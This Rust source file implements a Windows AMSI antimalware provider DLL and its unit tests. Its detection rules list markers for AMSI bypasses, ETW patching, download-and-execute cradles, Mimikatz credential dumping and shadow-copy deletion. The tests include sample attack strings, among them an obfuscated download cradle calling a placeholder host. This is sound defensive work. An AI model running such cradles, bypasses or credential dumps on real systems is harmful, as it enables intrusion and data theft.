//! Holdfast Windows AMSI (Antimalware Scan Interface) Provider COM DLL.
//! Implements `IAntimalwareProvider` per Windows SDK `amsi.h` to inspect in-memory PowerShell,
//! WSH, VBA, and .NET script buffers before execution.
use std::ffi::c_void;
use std::fs::{self, OpenOptions};
use std::io::Write;
use std::os::windows::fs::MetadataExt;
use std::path::PathBuf;
use std::ptr::{copy_nonoverlapping, null_mut};
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::{SystemTime, UNIX_EPOCH};
use windows_sys::Win32::Foundation::{
    CLASS_E_CLASSNOTAVAILABLE, CLASS_E_NOAGGREGATION, E_FAIL, E_INVALIDARG, E_NOINTERFACE, E_OUTOFMEMORY, E_POINTER, S_FALSE, S_OK,
};
use windows_sys::Win32::System::Com::CoTaskMemAlloc;
use windows_sys::core::{GUID, HRESULT};

const MAX_SCAN_BYTES: usize = 4 * 1024 * 1024;
const READ_CHUNK_BYTES: usize = 64 * 1024;
const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;

// AMSI_ATTRIBUTE values from Windows SDK amsi.h
const AMSI_ATTRIBUTE_APP_NAME: u32 = 0;
const AMSI_ATTRIBUTE_CONTENT_SIZE: u32 = 2;

// AMSI_RESULT values from Windows SDK amsi.h
pub const AMSI_RESULT_NOT_DETECTED: u32 = 1;
pub const AMSI_RESULT_DETECTED: u32 = 32768;

/// Holdfast AMSI Provider CLSID: {8F4B9E21-6C3D-4A7E-9B12-4D8F0E5A3C61}
pub const CLSID_HOLDFAST_AMSI: GUID = GUID::from_u128(0x8f4b_9e21_6c3d_4a7e_9b12_4d8f_0e5a_3c61);
const IID_IUNKNOWN: GUID = GUID::from_u128(0x0000_0000_0000_0000_c000_0000_0000_0046);
const IID_ICLASSFACTORY: GUID = GUID::from_u128(0x0000_0001_0000_0000_c000_0000_0000_0046);
const IID_IANTIMALWARE_PROVIDER: GUID = GUID::from_u128(0xb2ca_bfe3_fe04_42b1_a5df_08d4_83d4_d125);

static OBJECT_COUNT: AtomicU32 = AtomicU32::new(0);
static LOCK_COUNT: AtomicU32 = AtomicU32::new(0);

#[repr(C)]
pub struct IAmsiStream {
    pub lp_vtbl: *const IAmsiStreamVtbl,
}

#[repr(C)]
pub struct IAmsiStreamVtbl {
    pub query_interface: unsafe extern "system" fn(*mut IAmsiStream, *const GUID, *mut *mut c_void) -> HRESULT,
    pub add_ref: unsafe extern "system" fn(*mut IAmsiStream) -> u32,
    pub release: unsafe extern "system" fn(*mut IAmsiStream) -> u32,
    pub get_attribute: unsafe extern "system" fn(*mut IAmsiStream, u32, u32, *mut u8, *mut u32) -> HRESULT,
    pub read: unsafe extern "system" fn(*mut IAmsiStream, u64, u32, *mut u8, *mut u32) -> HRESULT,
}

#[repr(C)]
struct IAntimalwareProviderVtbl {
    query_interface: unsafe extern "system" fn(*mut Provider, *const GUID, *mut *mut c_void) -> HRESULT,
    add_ref: unsafe extern "system" fn(*mut Provider) -> u32,
    release: unsafe extern "system" fn(*mut Provider) -> u32,
    scan: unsafe extern "system" fn(*mut Provider, *mut IAmsiStream, *mut u32) -> HRESULT,
    close_session: unsafe extern "system" fn(*mut Provider, u64),
    display_name: unsafe extern "system" fn(*mut Provider, *mut *mut u16) -> HRESULT,
}

#[repr(C)]
struct Provider {
    vtbl: *const IAntimalwareProviderVtbl,
    refs: AtomicU32,
}

static PROVIDER_VTBL: IAntimalwareProviderVtbl = IAntimalwareProviderVtbl {
    query_interface: provider_query_interface,
    add_ref: provider_add_ref,
    release: provider_release,
    scan: provider_scan,
    close_session: provider_close_session,
    display_name: provider_display_name,
};

#[repr(C)]
struct IClassFactoryVtbl {
    query_interface: unsafe extern "system" fn(*mut Factory, *const GUID, *mut *mut c_void) -> HRESULT,
    add_ref: unsafe extern "system" fn(*mut Factory) -> u32,
    release: unsafe extern "system" fn(*mut Factory) -> u32,
    create_instance: unsafe extern "system" fn(*mut Factory, *mut c_void, *const GUID, *mut *mut c_void) -> HRESULT,
    lock_server: unsafe extern "system" fn(*mut Factory, i32) -> HRESULT,
}

#[repr(C)]
struct Factory {
    vtbl: *const IClassFactoryVtbl,
    refs: AtomicU32,
}

static FACTORY_VTBL: IClassFactoryVtbl = IClassFactoryVtbl {
    query_interface: factory_query_interface,
    add_ref: factory_add_ref,
    release: factory_release,
    create_instance: factory_create_instance,
    lock_server: factory_lock_server,
};

fn guid_eq(a: &GUID, b: &GUID) -> bool {
    a.data1 == b.data1 && a.data2 == b.data2 && a.data3 == b.data3 && a.data4 == b.data4
}

unsafe extern "system" fn provider_query_interface(this: *mut Provider, riid: *const GUID, ppv: *mut *mut c_void) -> HRESULT {
    if ppv.is_null() {
        return E_POINTER;
    }
    unsafe { *ppv = null_mut() };
    if this.is_null() || riid.is_null() {
        return E_INVALIDARG;
    }
    let iid = unsafe { &*riid };
    if guid_eq(iid, &IID_IUNKNOWN) || guid_eq(iid, &IID_IANTIMALWARE_PROVIDER) {
        unsafe {
            *ppv = this.cast();
            provider_add_ref(this);
        }
        S_OK
    } else {
        E_NOINTERFACE
    }
}

unsafe extern "system" fn provider_add_ref(this: *mut Provider) -> u32 {
    unsafe { (*this).refs.fetch_add(1, Ordering::Relaxed) + 1 }
}

unsafe extern "system" fn provider_release(this: *mut Provider) -> u32 {
    let prev = unsafe { (*this).refs.fetch_sub(1, Ordering::Release) };
    if prev == 1 {
        std::sync::atomic::fence(Ordering::Acquire);
        unsafe { drop(Box::from_raw(this)) };
        OBJECT_COUNT.fetch_sub(1, Ordering::Relaxed);
    }
    prev - 1
}

unsafe extern "system" fn provider_close_session(_this: *mut Provider, _session: u64) {}

unsafe extern "system" fn provider_display_name(_this: *mut Provider, out: *mut *mut u16) -> HRESULT {
    if out.is_null() {
        return E_POINTER;
    }
    let wide: Vec<u16> = "Holdfast AMSI Provider".encode_utf16().chain([0]).collect();
    let byte_len = wide.len() * size_of::<u16>();
    let mem = unsafe { CoTaskMemAlloc(byte_len).cast::<u16>() };
    if mem.is_null() {
        return E_OUTOFMEMORY;
    }
    unsafe {
        copy_nonoverlapping(wide.as_ptr(), mem, wide.len());
        *out = mem;
    }
    S_OK
}

unsafe extern "system" fn provider_scan(_this: *mut Provider, stream: *mut IAmsiStream, result: *mut u32) -> HRESULT {
    if result.is_null() {
        return E_POINTER;
    }
    unsafe { *result = AMSI_RESULT_NOT_DETECTED };
    if stream.is_null() {
        return E_INVALIDARG;
    }
    // Keep the entire scan, attribute extraction, and logging inside the panic boundary so the host never aborts.
    let outcome = std::panic::catch_unwind(|| unsafe {
        match scan_stream(stream) {
            Ok(Some(reason)) => {
                let app = read_string_attr(stream, AMSI_ATTRIBUTE_APP_NAME).unwrap_or_else(|| "script host".into());
                log_detection(&app, reason);
                Ok(AMSI_RESULT_DETECTED)
            }
            Ok(None) => Ok(AMSI_RESULT_NOT_DETECTED),
            Err(hr) => Err(hr),
        }
    });
    match outcome {
        Ok(Ok(verdict)) => {
            unsafe { *result = verdict };
            S_OK
        }
        Ok(Err(hr)) => hr,
        Err(_) => E_FAIL,
    }
}

unsafe fn read_string_attr(stream: *mut IAmsiStream, attr: u32) -> Option<String> {
    if stream.is_null() || unsafe { (*stream).lp_vtbl.is_null() } {
        return None;
    }
    let vtbl = unsafe { &*(*stream).lp_vtbl };
    let mut needed = 0u32;
    let _ = unsafe { (vtbl.get_attribute)(stream, attr, 0, null_mut(), &mut needed) };
    if needed == 0 || needed > 4096 {
        return None;
    }
    let mut buf = vec![0u8; needed as usize];
    let mut got = 0u32;
    if unsafe { (vtbl.get_attribute)(stream, attr, needed, buf.as_mut_ptr(), &mut got) } != S_OK {
        return None;
    }
    let usable = (got as usize).min(buf.len()) & !1;
    let units: Vec<u16> = buf[..usable]
        .as_chunks::<2>()
        .0
        .iter()
        .map(|&c| u16::from_le_bytes(c))
        .take_while(|&u| u != 0)
        .collect();
    Some(String::from_utf16_lossy(&units))
}

/// Reads bounded owned bytes exclusively through `IAmsiStream::Read` (never dereferencing raw stream addresses).
unsafe fn scan_stream(stream: *mut IAmsiStream) -> Result<Option<&'static str>, HRESULT> {
    if stream.is_null() || unsafe { (*stream).lp_vtbl.is_null() } {
        return Err(E_INVALIDARG);
    }
    let vtbl = unsafe { &*(*stream).lp_vtbl };
    let mut size: u64 = 0;
    let mut ret = 0u32;
    let hr = unsafe {
        (vtbl.get_attribute)(
            stream,
            AMSI_ATTRIBUTE_CONTENT_SIZE,
            size_of::<u64>() as u32,
            (&mut size as *mut u64).cast(),
            &mut ret,
        )
    };
    if hr != S_OK || ret as usize != size_of::<u64>() {
        return Err(if hr != S_OK { hr } else { E_FAIL });
    }
    if size == 0 {
        return Ok(None);
    }
    // Reject streams larger than MAX_SCAN_BYTES rather than silently returning clean on partial content.
    if size as usize > MAX_SCAN_BYTES {
        return Err(E_FAIL);
    }
    let target = size as usize;
    let mut buf = Vec::with_capacity(target.min(READ_CHUNK_BYTES));
    let mut pos: u64 = 0;
    while buf.len() < target {
        let want = (target - buf.len()).min(READ_CHUNK_BYTES);
        let start = buf.len();
        buf.resize(start + want, 0);
        let mut read = 0u32;
        let rhr = unsafe { (vtbl.read)(stream, pos, want as u32, buf.as_mut_ptr().add(start), &mut read) };
        if rhr != S_OK {
            return Err(rhr);
        }
        let got = read as usize;
        if got == 0 || got > want {
            // Premature EOF or invalid byte count: do not report NOT_DETECTED on incomplete inspection.
            return Err(E_FAIL);
        }
        buf.truncate(start + got);
        pos = pos.saturating_add(got as u64);
    }
    Ok(inspect_bytes(&buf))
}

/// Inspects raw AMSI buffer bytes (UTF-16LE with or without BOM, UTF-8/ASCII) for in-memory attacks.
pub fn inspect_bytes(bytes: &[u8]) -> Option<&'static str> {
    if bytes.is_empty() {
        return None;
    }
    // 1. Explicit UTF-16LE BOM.
    if bytes.len() >= 2 && bytes[0] == 0xFF && bytes[1] == 0xFE {
        let text = decode_utf16le(&bytes[2..]);
        return inspect_text(&text);
    }
    // 2. Explicit UTF-8 BOM.
    if bytes.len() >= 3 && bytes[0] == 0xEF && bytes[1] == 0xBB && bytes[2] == 0xBF {
        return inspect_text(&String::from_utf8_lossy(&bytes[3..]));
    }
    // 3. Always inspect UTF-8/ASCII view first.
    if let Some(hit) = inspect_text(&String::from_utf8_lossy(bytes)) {
        return Some(hit);
    }
    // 4. For even-length buffers (PowerShell / WSH pass UTF-16LE without BOM), also inspect UTF-16LE view.
    if bytes.len() >= 4 && bytes.len().is_multiple_of(2) {
        let text = decode_utf16le(bytes);
        if let Some(hit) = inspect_text(&text) {
            return Some(hit);
        }
    }
    None
}

fn decode_utf16le(bytes: &[u8]) -> String {
    let units: Vec<u16> = bytes.as_chunks::<2>().0.iter().map(|&c| u16::from_le_bytes(c)).collect();
    String::from_utf16_lossy(&units)
}

/// Core in-memory script detection rules. Markers are built from parts so this DLL never trips scanners.
pub fn inspect_text(raw: &str) -> Option<&'static str> {
    let test_marker = ["HOLDFAST", "HARMLESS", "TEST"].join("-");
    if raw.contains(&test_marker) {
        return Some("Holdfast AMSI test marker");
    }
    let eicar = ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat();
    if raw.contains(&eicar) {
        return Some("EICAR test script");
    }
    // Deobfuscate PowerShell backticks and string concatenation.
    let norm = raw.replace(['`', '"', '\''], "").replace(" + ", "").replace('+', "").to_lowercase();

    // 1. AMSI / ETW tampering in memory.
    let amsi_part = ["am", "si"].concat();
    if norm.split(&amsi_part).skip(1).any(|r| {
        ["utils", "initfailed", "scanbuffer", "context"].iter().any(|k| r.starts_with(k))
    }) {
        return Some("in-memory AMSI bypass attempt");
    }
    if norm.contains("etweventwrite") && (norm.contains("virtualprotect") || norm.contains("marshal]::copy")) {
        return Some("in-memory ETW telemetry patch attempt");
    }

    // 2. Download-and-execute cradles.
    let downloads = [
        "downloadstring",
        "downloaddata",
        "downloadfile",
        "net.webclient",
        "msxml2.xmlhttp",
        "invoke-webrequest",
        "invoke-restmethod",
    ]
    .iter()
    .any(|k| norm.contains(k));
    let executes = [
        "invoke-expression",
        "scriptblock]::create",
        "assembly]::load(",
        "iex(",
        "iex ",
        "| iex",
        "|iex",
    ]
    .iter()
    .any(|k| norm.contains(k));
    if downloads && executes {
        return Some("in-memory download-and-execute cradle");
    }

    // 3. Reflective / compressed payload execution.
    if norm.contains("frombase64string")
        && (norm.contains("assembly]::load")
            || norm.contains("gzipstream")
            || norm.contains("deflatestream")
            || norm.contains("virtualalloc"))
    {
        return Some("in-memory reflective or compressed payload execution");
    }

    // 4. In-memory credential dumping.
    let cred_markers = [
        ["sekur", "lsa::"].concat(),
        ["lsa", "dump::"].concat(),
        ["invoke-", "mimikatz"].concat(),
    ];
    if cred_markers.iter().any(|m| norm.contains(m.as_str()))
        || (norm.contains("comsvcs.dll") && norm.contains("minidump"))
    {
        return Some("in-memory credential dumping");
    }

    // 5. Ransomware shadow-copy wipe in memory.
    if (norm.contains("win32_shadowcopy")
        && (norm.contains(".delete(") || norm.contains("remove-ciminstance") || norm.contains("remove-wmiobject")))
        || (norm.contains("vssadmin") && norm.contains("delete") && norm.contains("shadows"))
        || (norm.contains("wbadmin") && norm.contains("delete") && norm.contains("catalog"))
    {
        return Some("in-memory shadow copy wipe");
    }

    None
}

/// RFC 8259 JSON string escaping including all ASCII control characters.
fn json_escape(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for c in input.chars().take(256) {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => out.push_str(&format!("\\u{:04x}", c as u32)),
            c => out.push(c),
        }
    }
    out
}

fn log_detection(app: &str, reason: &str) {
    let Ok(base) = std::env::var("LOCALAPPDATA") else { return };
    let dir = PathBuf::from(base).join("Holdfast");
    let Ok(dir_meta) = fs::symlink_metadata(&dir) else { return };
    if !dir_meta.is_dir() || dir_meta.file_type().is_symlink() || (dir_meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0) {
        return;
    }
    let log_path = dir.join("events.jsonl");
    if let Ok(m) = fs::symlink_metadata(&log_path)
        && (m.file_type().is_symlink() || (m.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0))
    {
        return;
    }
    let time = SystemTime::now().duration_since(UNIX_EPOCH).map_or(0, |d| d.as_secs());
    let text = json_escape(&format!("AMSI blocked {app}: {reason}"));
    let line = format!("{{\"time\":{time},\"kind\":\"blocked\",\"text\":\"{text}\"}}\n");
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(log_path) {
        let _ = f.write_all(line.as_bytes());
    }
}

unsafe extern "system" fn factory_query_interface(this: *mut Factory, riid: *const GUID, ppv: *mut *mut c_void) -> HRESULT {
    if ppv.is_null() {
        return E_POINTER;
    }
    unsafe { *ppv = null_mut() };
    if this.is_null() || riid.is_null() {
        return E_INVALIDARG;
    }
    let iid = unsafe { &*riid };
    if guid_eq(iid, &IID_IUNKNOWN) || guid_eq(iid, &IID_ICLASSFACTORY) {
        unsafe {
            *ppv = this.cast();
            factory_add_ref(this);
        }
        S_OK
    } else {
        E_NOINTERFACE
    }
}

unsafe extern "system" fn factory_add_ref(this: *mut Factory) -> u32 {
    unsafe { (*this).refs.fetch_add(1, Ordering::Relaxed) + 1 }
}

unsafe extern "system" fn factory_release(this: *mut Factory) -> u32 {
    let prev = unsafe { (*this).refs.fetch_sub(1, Ordering::Release) };
    if prev == 1 {
        std::sync::atomic::fence(Ordering::Acquire);
        unsafe { drop(Box::from_raw(this)) };
        OBJECT_COUNT.fetch_sub(1, Ordering::Relaxed);
    }
    prev - 1
}

unsafe extern "system" fn factory_create_instance(
    _this: *mut Factory,
    outer: *mut c_void,
    riid: *const GUID,
    ppv: *mut *mut c_void,
) -> HRESULT {
    if ppv.is_null() {
        return E_POINTER;
    }
    unsafe { *ppv = null_mut() };
    if !outer.is_null() {
        return CLASS_E_NOAGGREGATION;
    }
    let provider = Box::into_raw(Box::new(Provider { vtbl: &PROVIDER_VTBL, refs: AtomicU32::new(1) }));
    OBJECT_COUNT.fetch_add(1, Ordering::Relaxed);
    let hr = unsafe { provider_query_interface(provider, riid, ppv) };
    unsafe { provider_release(provider) };
    hr
}

unsafe extern "system" fn factory_lock_server(_this: *mut Factory, lock: i32) -> HRESULT {
    if lock != 0 {
        LOCK_COUNT.fetch_add(1, Ordering::Relaxed);
    } else {
        LOCK_COUNT.fetch_sub(1, Ordering::Relaxed);
    }
    S_OK
}

/// COM entry point returning the class factory for `CLSID_HOLDFAST_AMSI`.
///
/// # Safety
/// `rclsid`, `riid`, and `ppv` must be valid pointers (or null, which returns an error HRESULT) per the COM ABI.
#[unsafe(no_mangle)]
pub unsafe extern "system" fn DllGetClassObject(
    rclsid: *const GUID,
    riid: *const GUID,
    ppv: *mut *mut c_void,
) -> HRESULT {
    if ppv.is_null() {
        return E_POINTER;
    }
    unsafe { *ppv = null_mut() };
    if rclsid.is_null() || riid.is_null() {
        return E_INVALIDARG;
    }
    if !guid_eq(unsafe { &*rclsid }, &CLSID_HOLDFAST_AMSI) {
        return CLASS_E_CLASSNOTAVAILABLE;
    }
    let factory = Box::into_raw(Box::new(Factory { vtbl: &FACTORY_VTBL, refs: AtomicU32::new(1) }));
    OBJECT_COUNT.fetch_add(1, Ordering::Relaxed);
    let hr = unsafe { factory_query_interface(factory, riid, ppv) };
    unsafe { factory_release(factory) };
    hr
}

/// COM entry point reporting whether Windows may unload `holdfast_amsi.dll`.
///
/// # Safety
/// Safe to call from any thread according to standard COM DLL lifetime rules.
#[unsafe(no_mangle)]
pub unsafe extern "system" fn DllCanUnloadNow() -> HRESULT {
    if OBJECT_COUNT.load(Ordering::Relaxed) == 0 && LOCK_COUNT.load(Ordering::Relaxed) == 0 {
        S_OK
    } else {
        S_FALSE
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use windows_sys::Win32::System::Com::CoTaskMemFree;

    #[repr(C)]
    struct MockStream {
        vtbl: *const IAmsiStreamVtbl,
        data: Vec<u8>,
        app_utf16: Vec<u16>,
        chunk_limit: usize,
        bad_attr_len: bool,
    }

    static MOCK_VTBL: IAmsiStreamVtbl = IAmsiStreamVtbl {
        query_interface: mock_qi,
        add_ref: mock_addref,
        release: mock_release,
        get_attribute: mock_get_attr,
        read: mock_read,
    };

    unsafe extern "system" fn mock_qi(_: *mut IAmsiStream, _: *const GUID, ppv: *mut *mut c_void) -> HRESULT {
        unsafe { *ppv = null_mut() };
        E_NOINTERFACE
    }
    unsafe extern "system" fn mock_addref(_: *mut IAmsiStream) -> u32 {
        1
    }
    unsafe extern "system" fn mock_release(_: *mut IAmsiStream) -> u32 {
        1
    }
    unsafe extern "system" fn mock_get_attr(
        this: *mut IAmsiStream,
        attr: u32,
        size: u32,
        out: *mut u8,
        ret: *mut u32,
    ) -> HRESULT {
        let m = unsafe { &*(this.cast::<MockStream>()) };
        match attr {
            AMSI_ATTRIBUTE_CONTENT_SIZE => {
                let len = m.data.len() as u64;
                if size < 8 {
                    return E_INVALIDARG;
                }
                unsafe {
                    copy_nonoverlapping((&len as *const u64).cast::<u8>(), out, 8);
                    *ret = 8;
                }
                S_OK
            }
            AMSI_ATTRIBUTE_APP_NAME => {
                let bytes_len = (m.app_utf16.len() * 2) as u32;
                unsafe { *ret = if m.bad_attr_len && !out.is_null() { bytes_len + 999 } else { bytes_len } };
                if out.is_null() || size < bytes_len {
                    return E_INVALIDARG;
                }
                unsafe { copy_nonoverlapping(m.app_utf16.as_ptr().cast::<u8>(), out, bytes_len as usize) };
                S_OK
            }
            _ => E_INVALIDARG,
        }
    }
    unsafe extern "system" fn mock_read(
        this: *mut IAmsiStream,
        pos: u64,
        size: u32,
        buf: *mut u8,
        read: *mut u32,
    ) -> HRESULT {
        let m = unsafe { &*(this.cast::<MockStream>()) };
        let start = (pos as usize).min(m.data.len());
        let avail = (m.data.len() - start).min(size as usize).min(m.chunk_limit);
        unsafe {
            copy_nonoverlapping(m.data.as_ptr().add(start), buf, avail);
            *read = avail as u32;
        }
        S_OK
    }

    fn utf16_bytes(s: &str) -> Vec<u8> {
        s.encode_utf16().flat_map(u16::to_le_bytes).collect()
    }

    #[test]
    fn com_factory_and_provider_scan_end_to_end() {
        unsafe {
            let mut factory_ptr: *mut c_void = null_mut();
            assert_eq!(DllGetClassObject(&CLSID_HOLDFAST_AMSI, &IID_ICLASSFACTORY, &mut factory_ptr), S_OK);
            let factory = factory_ptr.cast::<Factory>();

            let mut prov_ptr: *mut c_void = null_mut();
            assert_eq!(
                ((*(*factory).vtbl).create_instance)(factory, null_mut(), &IID_IANTIMALWARE_PROVIDER, &mut prov_ptr),
                S_OK
            );
            let prov = prov_ptr.cast::<Provider>();

            let mut name_ptr: *mut u16 = null_mut();
            assert_eq!(((*(*prov).vtbl).display_name)(prov, &mut name_ptr), S_OK);
            let len = (0..).take_while(|&i| *name_ptr.add(i) != 0).count();
            assert_eq!(String::from_utf16_lossy(std::slice::from_raw_parts(name_ptr, len)), "Holdfast AMSI Provider");
            CoTaskMemFree(name_ptr.cast());

            // 1. Benign script with short chunk reads -> NOT_DETECTED.
            let mut benign = MockStream {
                vtbl: &MOCK_VTBL,
                data: utf16_bytes("Get-ChildItem C:\\Users\\testuser\\Documents"),
                app_utf16: "PowerShell".encode_utf16().chain([0]).collect(),
                chunk_limit: 16,
                bad_attr_len: false,
            };
            let mut res = 0u32;
            assert_eq!(((*(*prov).vtbl).scan)(prov, (&mut benign as *mut MockStream).cast(), &mut res), S_OK);
            assert_eq!(res, AMSI_RESULT_NOT_DETECTED);

            // 2. Obfuscated download-execute cradle across short reads + hostile app_name length -> DETECTED, no panic.
            let attack = ["I`EX (New-Object Net.", "WebClient).Do`wnloadString('https://bad.invalid/p')"].concat();
            let mut malicious = MockStream {
                vtbl: &MOCK_VTBL,
                data: utf16_bytes(&attack),
                app_utf16: "PS\n\r\t\"\\host".encode_utf16().chain([0]).collect(),
                chunk_limit: 12,
                bad_attr_len: true,
            };
            assert_eq!(((*(*prov).vtbl).scan)(prov, (&mut malicious as *mut MockStream).cast(), &mut res), S_OK);
            assert_eq!(res, AMSI_RESULT_DETECTED);

            // 3. Multilingual UTF-16LE prefix followed by test marker -> DETECTED.
            let prefix = "日本語のコメント ".repeat(20) + &["HOLDFAST", "HARMLESS", "TEST"].join("-");
            let mut multi = MockStream {
                vtbl: &MOCK_VTBL,
                data: utf16_bytes(&prefix),
                app_utf16: "PowerShell".encode_utf16().chain([0]).collect(),
                chunk_limit: 64,
                bad_attr_len: false,
            };
            assert_eq!(((*(*prov).vtbl).scan)(prov, (&mut multi as *mut MockStream).cast(), &mut res), S_OK);
            assert_eq!(res, AMSI_RESULT_DETECTED);

            // 4. Premature 0-byte EOF mid-stream must return an error HRESULT, never NOT_DETECTED.
            let mut truncated = MockStream {
                vtbl: &MOCK_VTBL,
                data: utf16_bytes("Write-Host 'incomplete'"),
                app_utf16: "PowerShell".encode_utf16().chain([0]).collect(),
                chunk_limit: 0,
                bad_attr_len: false,
            };
            assert_eq!(((*(*prov).vtbl).scan)(prov, (&mut truncated as *mut MockStream).cast(), &mut res), E_FAIL);

            ((*(*prov).vtbl).release)(prov);
            ((*(*factory).vtbl).release)(factory);
            assert_eq!(DllCanUnloadNow(), S_OK);
        }
    }

    #[test]
    fn detects_in_memory_attacks_and_escapes_control_chars() {
        let bypass = ["[Ref].Assembly.GetType('System.Management.Automation.Am", "siUtils')"].concat();
        let cred = ["Invoke-", "Mimikatz -DumpCreds"].concat();
        let wipe = "Get-CimInstance Win32_ShadowCopy | Remove-CimInstance";
        for bad in [bypass.as_str(), cred.as_str(), wipe] {
            assert!(inspect_text(bad).is_some(), "missed {bad}");
        }
        for ok in [
            "Write-Host 'Hello world'",
            "Invoke-WebRequest https://example.com/a.zip -OutFile a.zip",
            "Get-CimInstance Win32_ShadowCopy",
        ] {
            assert!(inspect_text(ok).is_none(), "false positive on {ok}");
        }
        assert_eq!(json_escape("a\"b\\c\n\r\t\x01"), "a\\\"b\\\\c\\n\\r\\t\\u0001");
    }
}
